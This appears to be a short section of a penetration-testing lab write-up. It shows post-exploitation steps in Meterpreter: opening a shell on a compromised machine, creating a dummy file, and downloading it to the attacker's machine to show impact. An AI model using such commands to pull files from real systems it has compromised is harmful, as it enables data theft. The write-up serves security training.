# Created a dummy file on the compromised machine and downloaded it through Meterpreter to demonstrate the impact of successful exploitation.

## Actions Taken:
### Opened a command shell from Meterpreter:
- meterpreter > shell
### Created a dummy file on the target system:
- echo This is dummy data > example.txt
### Exited the shell:
### Downloaded the file to the attacker’s machine:
meterpreter > download example.txt
<img width="1151" height="486" alt="Downloading File to the Attacker Machine" src="https://github.com/user-attachments/assets/228f0bc0-15da-4a23-a75a-12ae7d4fc483" />
